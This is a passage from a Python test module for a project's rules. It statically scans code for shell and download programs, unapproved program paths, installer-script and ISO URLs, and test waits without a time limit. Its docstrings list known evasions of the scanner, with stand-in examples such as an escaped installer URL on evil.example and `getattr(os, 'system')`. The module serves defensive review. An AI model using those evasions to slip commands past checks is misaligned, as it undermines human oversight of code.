HOST_INSTALLER = re.compile(rf"{INSTALLER_NAMES}(?![\w-]|\.\w)", re.IGNORECASE)  # `www.sh-cdn.example` is a host
PATH_INSTALLER = re.compile(rf"{INSTALLER_NAMES}{EXTENSION_END}", re.IGNORECASE)
CLOSERS = {"{": "}", "(": ")"}
# Whitelist of the extensions a file named by a URL in the code may have: data, never run.
DATA_EXTENSIONS = ("git", "html", "json", "png", "svg")
FILE_EXTENSION = re.compile(rf"\.(\d*[A-Za-z]\w*){EXTENSION_END}")  # a letter at least: `7z`, not the `.0` of v1.0


def rule_one(agents_text):
    return " ".join(agents_text.partition("\n1. ")[2].partition("\n2. ")[0].split())


def agents_ai_tools(text):
    """The `name · method · source` entries of rule 1 in AGENTS.md and the lines of that list that are not one.
    The list is the block under its header; a list item anywhere else in rule 1 is read as part of it too."""
    rule = text.partition("\n1. ")[2].partition("\n2. ")[0]
    before, _, after = rule.partition(AI_LIST_HEADER)
    block, _, rest = after.lstrip("\n").partition("\n\n")
    lines = [*block.splitlines(), *filter(LIST_ITEM.match, [*before.splitlines(), *rest.splitlines()])]
    matches = [(line, AI_LIST_LINE.fullmatch(line)) for line in lines]
    return [match.groups() for _, match in matches if match], [line for line, match in matches if not match]


def is_name(node, name):
    return isinstance(node, ast.Name) and node.id == name


def ai_tools_reads(tree):
    """The AI_TOOLS names in a known read: `x in AI_TOOLS`, `for x in AI_TOOLS`, `for … in AI_TOOLS.items()`,
    `AI_TOOLS[x]` and `AI_TOOLS.get(x)`. Its values are tuples of constants, so none of these can change it."""
    reads = []
    for node in ast.walk(tree):
        if isinstance(node, ast.Compare):
            reads += [right for operator, right in zip(node.ops, node.comparators)
                      if isinstance(operator, (ast.In, ast.NotIn))]
        elif isinstance(node, (ast.For, ast.comprehension)):
            loop = node.iter
            if isinstance(loop, ast.Call) and isinstance(loop.func, ast.Attribute) and loop.func.attr == "items":
                loop = loop.func.value
            reads.append(loop)
        elif isinstance(node, ast.Subscript) and isinstance(node.ctx, ast.Load):
            reads.append(node.value)
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute) and node.func.attr == "get":
            reads.append(node.func.value)
    return {id(node) for node in reads if is_name(node, "AI_TOOLS")}


def ai_tools_uses(tree, allowed):
    """The lines where AI_TOOLS appears other than as one of the `allowed` names: as a name, an attribute, an
    import, a parameter or the string "AI_TOOLS" (`globals()["AI_TOOLS"]`)."""
    for node in ast.walk(tree):
        if isinstance(node, ast.Name):
            if node.id == "AI_TOOLS" and id(node) not in allowed:
                yield node.lineno
            continue
        for _, value in ast.iter_fields(node):
            if "AI_TOOLS" in (value if isinstance(value, list) else [value]):
                yield getattr(node, "lineno", 0)


def code_ai_tools(source):
    """AI_TOOLS as written in the code: one literal dict of tuples that the file only reads in the known ways.
    A name built at run time (`globals()["AI_" + "TOOLS"]`) is not seen."""
    tree = ast.parse(source)
    definitions = [node for node in tree.body
                   if isinstance(node, ast.Assign) and len(node.targets) == 1 and is_name(node.targets[0], "AI_TOOLS")]
    if len(definitions) != 1:
        raise ValueError("AI_TOOLS must be defined exactly once")
    value = definitions[0].value
    if not (isinstance(value, ast.Dict) and all(
            isinstance(entry, ast.Tuple) and all(isinstance(item, ast.Constant) for item in entry.elts)
            for entry in value.values)):
        raise ValueError("AI_TOOLS must be a literal dict of tuples of constants")
    allowed = ai_tools_reads(tree) | {id(definitions[0].targets[0])}
    for line in ai_tools_uses(tree, allowed):
        raise ValueError(f"AI_TOOLS is used other than by a known read at line {line}")
    tools = {}
    for name, (binary, installer, target) in ast.literal_eval(definitions[0].value).items():
        if installer == "rpm":
            target = f"{target}/{name}.<arch>.rpm"
        tools[name] = (binary, AI_METHODS.get(installer, installer), target)
    return tools


def ai_tools_findings(source, agents_text):
    listed, unread = agents_ai_tools(agents_text)
    documented = {name: (method, target) for name, method, target in listed}
    found = [f"AGENTS.md line of the AI tools list not read: {line.strip()}" for line in unread]
    if len(documented) != len(listed):
        found.append("AGENTS.md lists a tool twice")
    if documented != APPROVED_AI_TOOLS:
        found.append("AGENTS.md list differs from the approved AI tools")
    try:
        tools = code_ai_tools(source)
    except ValueError as error:
        return [*found, str(error)]
    approved = {name: (APPROVED_AI_BINARIES[name], *entry) for name, entry in APPROVED_AI_TOOLS.items()}
    for name in sorted(tools.keys() | approved.keys()):
        if tools.get(name) != approved.get(name):
            found.append(f"AI tool {name!r} differs from the approved list: {tools.get(name)}")
    return found


def real_names(node, imported):
    """Every name `node` may stand for: the one written and, if imported, each real name bound to it."""
    if isinstance(node, ast.Name):
        return {node.id, *(name for _, name in imported.get(node.id, ()))}
    return {node.attr} if isinstance(node, ast.Attribute) else set()


def text_of(node):
    """The text of a str or bytes constant or of an f-string without variables, else None."""
    if isinstance(node, ast.JoinedStr) and all(isinstance(part, ast.Constant) for part in node.values):
        return "".join(part.value for part in node.values)
    if isinstance(node, ast.Constant) and isinstance(node.value, (str, bytes)):
        return node.value if isinstance(node.value, str) else node.value.decode("utf-8", "replace")
    return None


def program_words(node, imported):
    """What a value may name as a program: `bash` for BASH, webicons.BASH and "/usr/bin/bash"."""
    text = text_of(node)
    if text is not None:
        return {text.rsplit("/", 1)[-1]}
    return {name.lower() for name in real_names(node, imported)} or {None}


def assigned_values(node, imported):
    """The values an expression may give: each side of `a or b` and `a if c else b`, and what `:=`, str(),
    Path(), os.fspath() or an f-string of one value pass on."""
    if isinstance(node, ast.BoolOp):
        return [item for value in node.values for item in assigned_values(value, imported)]
    if isinstance(node, ast.IfExp):
        return [*assigned_values(node.body, imported), *assigned_values(node.orelse, imported)]
    if isinstance(node, ast.NamedExpr):
        return assigned_values(node.value, imported)
    if isinstance(node, ast.JoinedStr) and len(node.values) == 1 and isinstance(node.values[0], ast.FormattedValue):
        return assigned_values(node.values[0].value, imported)
    if isinstance(node, ast.Call) and len(node.args) == 1 and real_names(node.func, imported) & set(PATH_CALLS):
        return assigned_values(node.args[0], imported)
    return [node]


def is_bare_program(node):
    """A string whose first word is a program: "bash", or a command line such as the one `env -S` takes."""
    words = (text_of(node) or "").split(maxsplit=1)
    return bool(words) and words[0].rsplit("/", 1)[-1] in PROCESS_NAMES


def is_process_reference(node, imported):
    """A program by constant name, absolute path or `which()`; bare strings depend on where they are."""
    if isinstance(node, (ast.Name, ast.Attribute)):
        return isinstance(node.ctx, ast.Load) and any(
            name.lower() in PROCESS_NAMES for name in real_names(node, imported))
    if isinstance(node, (ast.Constant, ast.JoinedStr)):
        return is_bare_program(node) and text_of(node).startswith("/")
    if isinstance(node, ast.Call) and "which" in real_names(node.func, imported):
        return any(is_bare_program(value) for arg in node.args for value in assigned_values(arg, imported))
    return False


def may_be_reference(node, imported):
    return any(is_process_reference(value, imported) for value in assigned_values(node, imported))


def may_be_bare(node, imported):
    return any(map(is_bare_program, assigned_values(node, imported)))


def names_a_command(elements, imported):
    """A bare program name anywhere in the list, since any earlier element may run it (sudo, env, runuser…).
    Only after a package manager is it a package name (`[SUDO, DNF5, "install", "curl"]`)."""
    for element in elements:
        if may_be_bare(element, imported):
            return True
        if all(program_words(value, imported) <= set(PACKAGE_MANAGERS)
               for value in assigned_values(element, imported)):
            return False
    return False


def imported_names(tree):
    """{local name: {(module, real name)}} of every `from … import` and `import … as` of the file (module "" for
    the latter). A name bound twice keeps both. `from os|subprocess import *` binds the calls that matter."""
    names = {}
    for node in ast.walk(tree):
        if not isinstance(node, (ast.Import, ast.ImportFrom)):
            continue
        module = node.module if isinstance(node, ast.ImportFrom) else ""
        for alias in node.names:
            if alias.name == "*":
                for name in STAR_CALLS.get(module, ()):
                    names.setdefault(name, set()).add((module, name))
            else:
                names.setdefault(alias.asname or alias.name, set()).add((module, alias.name))
    return names


def is_false(node):
    return isinstance(node, ast.Constant) and node.value is False


def may_pass_shell(keyword, imported):
    """`shell=` other than False, also inside a literal `**` dict."""
    if keyword.arg == "shell":
        return not is_false(keyword.value)
    return keyword.arg is None and any(
        isinstance(key, ast.Constant) and key.value in ("shell", "executable", "args")
        for value in assigned_values(keyword.value, imported) if isinstance(value, ast.Dict) for key in value.keys)


def calls_subprocess(call, imported):
    """`subprocess.run`, also through `import subprocess as sp`, or a name imported from subprocess."""
    if isinstance(call.func, ast.Attribute):
        return "subprocess" in real_names(call.func.value, imported)
    return isinstance(call.func, ast.Name) and any(
        module == "subprocess" for module, _ in imported.get(call.func.id, ()))


def hides_keywords(call, imported):
    """A call to subprocess with a `**` that may be other than a literal dict of constant keys: it may hold
    shell= or executable=."""
    return calls_subprocess(call, imported) and any(
        keyword.arg is None and not all(
            isinstance(value, ast.Dict) and all(isinstance(key, ast.Constant) for key in value.keys)
            for value in assigned_values(keyword.value, imported))
        for keyword in call.keywords)


def passes_shell_by_position(call, imported):
    """shell= given by position to a subprocess call that takes Popen's arguments."""
    return (calls_subprocess(call, imported) and bool(real_names(call.func, imported) & set(POPEN_CALLS))
            and len(call.args) > SHELL_POSITION and not is_false(call.args[SHELL_POSITION]))


def passes_a_command(call, imported):
    """os.system and similar, `shell=`, or a program given to a call that runs it or builds an argument list."""
    if (any(may_pass_shell(keyword, imported) for keyword in call.keywords) or hides_keywords(call, imported)
            or passes_shell_by_position(call, imported)):
        return True
    names = real_names(call.func, imported)
    if isinstance(call.func, ast.Name):
        bindings = {("", call.func.id), *imported.get(call.func.id, ())}
    else:
        bindings = {("os", name) for name in names}  # `x.system(…)`, whatever the module is called
    shell = any(name in SHELL_CALLS and (name not in OS_SHELL_CALLS or module == "os") for module, name in bindings)
    if shell and (call.args or call.keywords):  # any argument, by position or by name
        return True
    values = [keyword.value for keyword in call.keywords if keyword.arg == "executable"]
    if any(name in SINK_CALLS or name.startswith(SINK_PREFIXES) for name in names):
        values += [*call.args, *(keyword.value for keyword in call.keywords if keyword.arg in PROGRAM_KEYWORDS)]
    return any(may_be_reference(value, imported) or may_be_bare(value, imported) for value in values)


def process_references(source):
    """{function: [code]} of what names a download or shell program as a command, as `ast.unparse` writes it:
    lists and tuples, assignments of the program, dict keys and values, parameter defaults, calls that run it and
    any string that is the name of its constant (`getattr(webicons, "CURL")`).
    Only the names of PROCESS_NAMES count, and that list is closed. A program read from a table by subscript
    (`COMPONENTS['npm'][0]`) is not seen here: holder_reads records it.
    It reads the code, not the values. Limits, not seen (examples, not exhaustive; AGENTS.md cites them too):
    names built at run time;
    bare strings stored in variables, dicts or defaults; functions or modules renamed by assignment (`r = run`,
    `sp = subprocess`); a function that returns the program (`return BASH`); the program inside a set or a
    comprehension, or given to a function not listed here (`functools.partial`, `appendleft`); `which(cmd=…)`;
    a path transformed by a method or function (`Path(BASH).resolve()`, `os.path.realpath(BASH)`); `*`
    arguments and later changes of a variable."""
    found = {}
    tree = ast.parse(source)
    imported = imported_names(tree)

    def visit(node, scope):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            scope = node.name
        children = ast.iter_child_nodes(node)
        if isinstance(node, ast.Call) and is_name(node.func, "map") and node.args and is_name(node.args[0], "available"):
            # `map(available, (CURL, BASH))` only asks whether they exist: that tuple is no command, but what
            # it holds is read.
            children = [inner for arg in node.args[1:]
                        for inner in (arg.elts if isinstance(arg, (ast.List, ast.Tuple)) else [arg])]
        hit = False
        if isinstance(node, (ast.List, ast.Tuple)):
            hit = (any(may_be_reference(element, imported) for element in node.elts)
                   or names_a_command(node.elts, imported))
        elif isinstance(node, (ast.Assign, ast.AnnAssign, ast.NamedExpr)) and node.value is not None:
            hit = may_be_reference(node.value, imported)
        elif isinstance(node, ast.Call):
            hit = passes_a_command(node, imported)
        elif isinstance(node, (ast.Dict, ast.arguments)):
            held = ([*node.keys, *node.values] if isinstance(node, ast.Dict)
                    else [*node.defaults, *node.kw_defaults])
            hit = any(may_be_reference(value, imported) for value in held)
        elif isinstance(node, ast.Constant):
            hit = text_of(node) in PROGRAM_CONSTANTS
        if hit:
            found.setdefault(scope, []).append(ast.unparse(node))
        for child in children:
            visit(child, scope)

    visit(tree, "<module>")
    return found


def scoped_nodes(tree):
    """(node, name of the innermost function or "<module>") of every node under `tree`."""
    def walk(parent, scope):
        if isinstance(parent, (ast.FunctionDef, ast.AsyncFunctionDef)):
            scope = parent.name
        for child in ast.iter_child_nodes(parent):
            yield child, scope
            yield from walk(child, scope)

    yield from walk(tree, "<module>")


def parent_nodes(tree):
    return {id(child): node for node in ast.walk(tree) for child in ast.iter_child_nodes(node)}


def outside_functions(node):
    for child in ast.iter_child_nodes(node):
        if not isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef, ast.Lambda)):
            yield child
            yield from outside_functions(child)


def module_holders(source):
    """The names of the module or class level tables, bound with `=` or `:=`, that hold a download or shell
    program."""
    tree = ast.parse(source)
    imported = imported_names(tree)
    containers = (ast.List, ast.Tuple, ast.Dict, ast.Set, ast.ListComp, ast.SetComp, ast.DictComp, ast.GeneratorExp)
    found = set()
    for node in outside_functions(tree):
        if not isinstance(node, (ast.Assign, ast.AnnAssign, ast.AugAssign, ast.NamedExpr)) or node.value is None:
            continue
        inner = list(ast.walk(node.value))
        if (any(isinstance(item, containers)
                or isinstance(item, ast.Call) and "dict" in real_names(item.func, imported) for item in inner)
                and any(is_process_reference(item, imported) or is_bare_program(item) for item in inner)):
            targets = node.targets if isinstance(node, ast.Assign) else [node.target]
            found |= {name.id for target in targets for name in ast.walk(target) if isinstance(name, ast.Name)}
    return found


def target_text(target):
    """A target without the parentheses of its tuples, which Python versions write differently."""
    if isinstance(target, (ast.Tuple, ast.List)):
        return ", ".join(map(target_text, target.elts))
    return ast.unparse(target)


def holder_read(node, parents):
    """What is read from a table mentioned at `node`, or None for a membership test."""
    parent = parents[id(node)]
    while (isinstance(parent, (ast.Subscript, ast.Attribute)) and parent.value is node
           or isinstance(parent, ast.Call) and parent.func is node):
        node, parent = parent, parents[id(parent)]
    if (isinstance(parent, ast.Compare) and node in parent.comparators
            and all(isinstance(operator, (ast.In, ast.NotIn)) for operator in parent.ops)):
        return None
    if isinstance(parent, (ast.Assign, ast.AnnAssign, ast.NamedExpr)) and parent.value is node:
        targets = parent.targets if isinstance(parent, ast.Assign) else [parent.target]
        return f"{' = '.join(map(target_text, targets))} = {ast.unparse(node)}"
    if isinstance(parent, (ast.For, ast.AsyncFor, ast.comprehension)) and parent.iter is node:
        return f"for {target_text(parent.target)} in {ast.unparse(node)}"
    return ast.unparse(node)


def holder_reads(source):
    """{function: [code]} of every mention of a table that holds a download or shell program: by name, attribute,
    import or a string with its name."""
    tree = ast.parse(source)
    imported = imported_names(tree)
    parents = parent_nodes(tree)
    holders = set(PROGRAM_HOLDERS) | module_holders(source)
    found = {}
    for node, scope in scoped_nodes(tree):
        if isinstance(node, (ast.Import, ast.ImportFrom)):
            if any(alias.name in holders for alias in node.names):
                found.setdefault(scope, []).append(ast.unparse(node))
            continue
        if isinstance(node, ast.Name):
            hit = isinstance(node.ctx, ast.Load) and bool(real_names(node, imported) & holders)
        elif isinstance(node, ast.Attribute):
            hit = node.attr in holders
        else:
            hit = isinstance(node, ast.Constant) and isinstance(node.value, str) and node.value in holders
        text = holder_read(node, parents) if hit else None
        if text:
            found.setdefault(scope, []).append(text)
    return found


def which_uses(source):
    """{function: [code]} of each `shutil.which` that is not a direct lookup of an approved program."""
    tree = ast.parse(source)
    imported = imported_names(tree)
    parents = parent_nodes(tree)
    found = {}
    for node, scope in scoped_nodes(tree):
        if isinstance(node, ast.Attribute):
            mention = node.attr == "which" and "shutil" in real_names(node.value, imported)
        else:
            mention = (isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load)
                       and ("shutil", "which") in imported.get(node.id, ()))
        if not mention:
            continue
        parent = parents[id(node)]
        if isinstance(parent, ast.Call) and parent.func is node:
            looked = [*parent.args[:1], *(keyword.value for keyword in parent.keywords if keyword.arg == "cmd")]
            if looked and all(text_of(value) in APPROVED_WHICH
                              for argument in looked for value in assigned_values(argument, imported)):
                continue
        found.setdefault(scope, []).append(ast.unparse(parent))
    return found


def path_mentions(tree):
    """Every program path written in a string; the variables of an f-string read as `{}`."""
    parts = {id(part) for node in ast.walk(tree) if isinstance(node, ast.JoinedStr)
             for part in node.values if isinstance(part, ast.Constant)}
    for node in ast.walk(tree):
        if isinstance(node, ast.JoinedStr):
            text = "".join(part.value if isinstance(part, ast.Constant) else "{}" for part in node.values)
        else:
            text = None if id(node) in parts else text_of(node)
        if text is not None:
            yield from PROGRAM_PATH.findall(text)


def launched_programs(node, imported):
    """The literal programs an argument list or command line starts with."""
    for value in assigned_values(node, imported):
        if isinstance(value, ast.Starred):
            yield from launched_programs(value.value, imported)
        elif isinstance(value, ast.BinOp) and isinstance(value.op, ast.Add):
            yield from launched_programs(value.left, imported)
        elif isinstance(value, (ast.List, ast.Tuple)):
            if value.elts and isinstance(value.elts[0], ast.Starred):
                yield from launched_programs(value.elts[0], imported)
            elif value.elts:
                for item in assigned_values(value.elts[0], imported):
                    text = text_of(item)
                    if text is not None:
                        yield text
        else:
            yield from (text_of(value) or "").split(maxsplit=1)[:1]


def launches(call, imported):
    """The literal programs a subprocess, os.exec*, os.spawn* or create_subprocess_exec call starts."""
    names = real_names(call.func, imported)
    values = [keyword.value for keyword in call.keywords if keyword.arg == "executable"]
    position, keywords = None, ()
    if "create_subprocess_exec" in names or (names & set(RUN_CALLS) and calls_subprocess(call, imported)):
        position, keywords = 0, ("args", "program")
    elif any(map(OS_PROGRAM_CALL.fullmatch, names)):
        position = 1 if any(name.startswith("spawn") for name in names) else 0
        keywords = ("file", "path")
    if position is not None:
        values += call.args[position:position + 1]
        values += [keyword.value for keyword in call.keywords if keyword.arg in keywords]
    if names & set(POPEN_CALLS) and calls_subprocess(call, imported):  # `Popen(argv, -1, "/opt/x")`
        values += call.args[EXECUTABLE_POSITION:EXECUTABLE_POSITION + 1]
    return [program for value in values for program in launched_programs(value, imported)]


def unapproved_programs(name, source):
    r"""Program paths outside the approved list, written in any string, and literal programs run without one.

    A static safety net, not a complete analyzer; what it does not see is left to review.

    Known cases not detected (examples, not exhaustive):
    - an argv or program written as another expression (wrapped in a call, sliced, repeated, indexed, in a
      comprehension, unpacked or on the right of a concatenation, of which only the left side is read):
      `subprocess.run(list(["evil", u]))`, `subprocess.run(["evil", u][:])`, `subprocess.run(["evil"] * 1)`,
      `subprocess.run([["evil"][0], u])`, `subprocess.run([x for x in ("evil", u)])`,
      `subprocess.run(*[["evil", u]])`, `subprocess.run([] + ["evil"])`.
    - a function or module obtained by its written name, without assigning it: `getattr(os, "system")(line)`,
      `getattr(subprocess, "run")(["evil"])`, `getattr(shutil, "which")("evil")`,
      `__import__("subprocess").run(["evil"])` or `which("evil")` after `from shutil import *`.
    - a new module table bound without `=` or `:=`, which PROGRAM_HOLDERS is not required to list:
      `for T in ({"a": "npm"},):`.
    - a URL with its extension written with string escapes: `"https://evil.example/i.\x73h"`,
      `"https://evil.example/i\u002esh"`.
    - a path right after a letter, a digit, `_`, `.`, `~` or `-`, such as one stuck to its option:
      `"-x/usr/bin/evil"`.
    - an argv stored in a variable before it runs, when its program is outside the closed list and has no path
      or one outside the directories of PROGRAM_PATH: `argv = ["/opt/evil", u]`.
    """
    tree = ast.parse(source)
    imported = imported_names(tree)
    for path in path_mentions(tree):
        if path not in APPROVED_PROGRAM_PATHS and (name, path) not in APPROVED_PATH_TEMPLATES:
            yield f"{name}: program path outside the approved list: {path}"
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            for program in launches(node, imported):
                if program not in APPROVED_PROGRAM_PATHS:
                    yield f"{name}: program run outside the approved list: {program}"


def placeholder_end(line, start):
    """The index after the bracket that closes the one at `start`, skipping quoted text; None if it stays open."""
    depth, quote = 0, ""
    for index in range(start, len(line)):
        char = line[index]
        if quote:
            quote = "" if char == quote else quote
        elif char in "\"'`":
            quote = char
        elif char == line[start]:
            depth += 1
        elif char == CLOSERS[line[start]]:
            depth -= 1
            if not depth:
                return index + 1
    return None


def unlisted_extension(shape):
    """Whether the file a URL names (its last path segment, query or fragment) has an extension that is not one of
    DATA_EXTENSIONS. A host has no file: `https://claude.ai/`."""
    path, *extra = re.split(r"[?#]", shape)
    files = [path.rstrip("/").rpartition("/")[2]] if "/" in path.rstrip("/") else []
    files += [value for part in extra for value in re.split(r"[&=;/]", part)]
    return any(extension.lower() not in DATA_EXTENSIONS
               for file in files for extension in FILE_EXTENSION.findall(file))


def installer_urls(line):
    """The installer URLs named in a line, whole: an installer extension anywhere in them, or a file with an
    extension that is not a data one. A `{…}`, `${…}` or `$(…)` placeholder is part of the URL with whatever it
    holds; the extension has to be written outside of them. Parentheses are part of the URL too, except a `)`
    without its `(` in it: that one closes what holds the URL. `%XX` is decoded once before reading extensions.
    The scheme may be disguised (`https:[/][/]host`, `https:\\/\\/host`): it is read as `https://host`."""
    line = undisguised(line)
    for start in URL_START.finditer(line):
        index, shape, depth = start.end(), "", 0
        while index < len(line):
            char = line[index]
            end = None
            if char == "{" or line.startswith("$(", index):
                end = placeholder_end(line, index + (char == "$"))
            if end:
                shape, index = shape + "{}", end
            elif char.isspace() or char in URL_DELIMITERS or (char == ")" and not depth):
                break
            else:
                depth += (char == "(") - (char == ")")
                shape, index = shape + char, index + 1
        shape = unquote(shape)  # `i%2Esh` names i.sh
        host = re.split(r"[/?#]", shape, maxsplit=1)[0]
        if HOST_INSTALLER.search(host) or PATH_INSTALLER.search(shape, len(host)) or unlisted_extension(shape):
            yield line[start.start():index].rstrip(".,;:")  # punctuation of the sentence or command


def installer_url_findings(name, text):
    approved_urls = {target for method, target in APPROVED_AI_TOOLS.values() if method == "bash"}
    for number, line in enumerate(text.splitlines(), 1):
        for url in installer_urls(line):
            if url not in approved_urls:
                yield f"{name}:{number}: installer URL outside the approved list: {url}"


# AGENTS.md rule 1, item (f): the project downloads and publishes no ISO, so any URL that names an `.iso` file,
# in any versioned text file, is a finding, with no exception. The file name is read anywhere in the URL, and a
# disguised scheme (`https:[/][/]`, `https:\/\/`) is read as the `https://` it stands for.
ISO_NAME = re.compile(r"\.iso(?![A-Za-z0-9_])", re.IGNORECASE)


def iso_url_findings(name, text):
    for number, line in enumerate(text.splitlines(), 1):
        plain = undisguised(line)
        for start in URL_START.finditer(plain):
            end = start.end()
            while end < len(plain) and not (plain[end].isspace() or plain[end] in "\"'`<>"):  # `${…}` stays inside
                end += 1
            url = plain[start.start():end].rstrip(".,;:)")  # punctuation of the sentence or command
            if ISO_NAME.search(unquote(url)):
                yield f"{name}:{number}: ISO URL not allowed: {url}"


def python_sources():
    for name in scanned_names():
        if not name.startswith(("bin/", "lib/", "scripts/", "shell/")):
            continue
        text = (ROOT / name).read_text(encoding="utf-8", errors="replace")
        first = text.partition("\n")[0]
        if name.endswith(".py") or (first.startswith("#!") and "python" in first):
            yield name, text


# Test hygiene (#211): a wait without a limit hangs the suite, and a probe that outlives its test keeps
# writing into the temporary directory while it is removed.
SUBPROCESS_WAITS = tuple(f"subprocess.{name}" for name in
                         ("run", "call", "check_call", "check_output", "getoutput", "getstatusoutput"))
PROBE_PROGRAM = re.compile(
    r"\bQS\b|\bQML_TEST\b|quickshell|qmltestrunner|\bwhich\(.qs.\)|\binstaller-preview\b")
# The one place that may start a process with Popen: it ends the group before waiting for it.
GROUP_HELPER = "tests/unit/probe_process.py"


def is_none(node):
    return isinstance(node, ast.Constant) and node.value is None


def omits_limit(arguments, position):
    """Whether the positional arguments leave out the time limit, or give it as None."""
    return len(arguments) <= position or is_none(arguments[position])


def unbounded_wait(node):
    """Whether this call can wait for ever."""
    called = ast.unparse(node.func)
    method = node.func.attr if isinstance(node.func, ast.Attribute) else ""
    limit = next((keyword.value for keyword in node.keywords if keyword.arg == "timeout"), None)
    if limit is not None:
        return is_none(limit)
    # They wait for whoever types or writes, and take no limit at all.
    if called in ("input", "builtins.input") or method in ("readline", "readlines"):
        return True
    # real_run is the name the fakes give the unpatched subprocess.run.
    if called in (*SUBPROCESS_WAITS, "real_run"):
        return True
    if called in ("os.wait", "os.wait3", "os.wait4", "os.waitpid", "os.waitid"):
        return "WNOHANG" not in ast.unparse(node)
    if called in ("fcntl.flock", "fcntl.lockf"):
        return not re.search(r"LOCK_NB|LOCK_UN", ast.unparse(node))
    if called == "select.select":
        return omits_limit(node.args, 3)
    if method in ("wait", "join"):  # str.join and os.path.join always take an argument
        return omits_limit(node.args, 0)
    if method in ("communicate", "wait_for"):
        return omits_limit(node.args, 1)
    return False


def wait_findings(name, source):
    """Line numbers of the waits without a limit in a test file."""
    found = []
    for node in ast.walk(ast.parse(source)):
        if not isinstance(node, ast.Call):
            continue
        # A bare Popen outlives a failed test, and leaving its block waits for the child without a limit:
        # popen_in_group does neither.
        popen = name != GROUP_HELPER and ast.unparse(node.func) in ("subprocess.Popen", "Popen")
        if popen or unbounded_wait(node):
            found.append(node.lineno)
    return sorted(found)


FUNCTIONS = (ast.FunctionDef, ast.AsyncFunctionDef)


def enclosing_functions(tree):
    """The innermost function around each node that has one."""
    scopes = {}
    for function in ast.walk(tree):  # breadth first: an inner function overwrites the outer one
        if isinstance(function, FUNCTIONS):
            scopes.update((node, function) for statement in function.body for node in ast.walk(statement))
    return scopes


def bound_values(tree):
    """Every value each name or attribute is ever given, annotated and augmented assignments included."""
    values = {}
    for node in ast.walk(tree):
        if isinstance(node, ast.Assign):
            targets = node.targets
        elif isinstance(node, (ast.AnnAssign, ast.AugAssign, ast.NamedExpr)) and node.value is not None:
            targets = [node.target]
        else:
            continue
        for target in targets:
            if isinstance(target, (ast.Name, ast.Attribute)):
                values.setdefault(ast.unparse(target), []).append(node.value)
    return values


def parameter_values(tree, function, name):
    """What the parameter is given in this file: its default and the arguments of the calls of the function."""
    signature = function.args
    positional = [argument.arg for argument in (*signature.posonlyargs, *signature.args)]
    defaults = dict(zip(reversed(positional), reversed(signature.defaults)))
    defaults.update((argument.arg, value) for argument, value in zip(signature.kwonlyargs, signature.kw_defaults))
    if defaults.get(name) is not None:
        yield defaults[name]
    method = positional[:1] in (["self"], ["cls"])
    positional = positional[method:]
    for call in ast.walk(tree):
        if not isinstance(call, ast.Call):
            continue
        if ast.unparse(call.func) not in ((f"self.{function.name}", f"cls.{function.name}") if method
                                          else (function.name,)):
            continue
        if name in positional:
            yield from call.args[positional.index(name):positional.index(name) + 1]
        elif signature.vararg and name == signature.vararg.arg:
            yield from call.args[len(positional):]
        yield from (keyword.value for keyword in call.keywords if keyword.arg == name)


def command_texts(tree, command):
    """The source of a command and of everything its names stand for."""
    scopes, assigned = enclosing_functions(tree), bound_values(tree)
    pending, seen = [command], set()
    while pending:
        expression = pending.pop()
        yield ast.unparse(expression)
        function = scopes.get(expression)
        parameters = [] if function is None else [
            argument.arg for argument in ast.walk(function.args)
            if isinstance(argument, ast.arg) and argument.arg not in ("self", "cls")]
        for node in ast.walk(expression):
            if not isinstance(node, (ast.Name, ast.Attribute)):
                continue
            name = ast.unparse(node)
            key = (name, function if name in parameters else None)
            if key in seen:
                continue
            seen.add(key)
            pending += parameter_values(tree, function, name) if name in parameters else assigned.get(name, [])


def ungrouped_probe_findings(source):
    """Line numbers of the Quickshell or QML runner launches that do not end their process group."""
    tree = ast.parse(source)
    found = []
    for node in ast.walk(tree):
        if not isinstance(node, ast.Call):
            continue
        if ast.unparse(node.func) not in (*SUBPROCESS_WAITS, "subprocess.Popen"):
            continue
        command = node.args[0] if node.args else next(
            (keyword.value for keyword in node.keywords if keyword.arg == "args"), None)
        if command is not None and any(PROBE_PROGRAM.search(text) for text in command_texts(tree, command)):
            found.append(node.lineno)
    return sorted(found)


def unexplained_exec_findings(source):
    """Line numbers of exec or eval calls whose line gives no reason to silence the security lint."""
    lines = source.splitlines()
    return sorted(node.lineno for node in ast.walk(ast.parse(source))
                  if isinstance(node, ast.Call) and isinstance(node.func, ast.Name)
                  and node.func.id in ("exec", "eval")
                  and not re.search(r"# noqa: S(?:102|307) - \S", lines[node.lineno - 1]))


# Runs with a pseudo-terminal as its input and controlling terminal, with lines already typed in it: anything it
# manages to read is what a test could have waited for.
TERMINAL_PROBE = """
import os, subprocess, sys
import tests
try:
    print("input read", repr(input()))
except AssertionError:
    print("input refused")
print("stdin", repr(sys.stdin.read()))
try:
    os.close(os.open("/dev/tty", os.O_RDONLY))
    print("tty open")
except OSError:
    print("no tty")
subprocess.run(["/usr/bin/sh", "-c", 'read -r line && echo "child read"; (: </dev/tty) 2>/dev/null && echo "child tty"; '
                'echo child done'], check=True, timeout=10)
"""


def test_sources():
    for path in sorted((ROOT / "tests").rglob("*.py")):
        yield path.relative_to(ROOT).as_posix(), path.read_text(encoding="utf-8")


class ProjectRulesTests(unittest.TestCase):
    MAINTENANCE = MAINTENANCE

    def test_this_run_cannot_read_from_the_terminal(self):
        self.assertIs(builtins.input, tests.refuse_input)
        self.assertEqual(os.fstat(0).st_rdev, os.stat(os.devnull).st_rdev)
        with self.assertRaises(OSError):  # the installer asks there when its input is not a terminal
            os.close(os.open("/dev/tty", os.O_RDONLY))

    def test_tests_started_in_a_terminal_cannot_read_from_it(self):
        # The redirection makes the pseudo-terminal the controlling one of the new session.
        for case, launch in (("session leader", 'exec "$2" -u -c "$3" <"$1"'),
                             ("child of the leader", 'exec <"$1"; "$2" -u -c "$3"; exit')):
            master, slave = pty.openpty()
            try:
                os.write(master, b"typed\nmore\n\x04")
                with self.subTest(case):
                    result = run_in_group(["/usr/bin/sh", "-c", launch, "sh", os.ttyname(slave), sys.executable,
                                           TERMINAL_PROBE], timeout=20, cwd=ROOT)
                    self.assertEqual(result.stdout.splitlines(),
                                     ["input refused", "stdin ''", "no tty", "child done"], result.stderr)
            finally:
                os.close(slave)
                os.close(master)

    def test_no_test_waits_without_a_limit(self):
        found = [f"{name}:{line}" for name, source in test_sources() for line in wait_findings(name, source)]
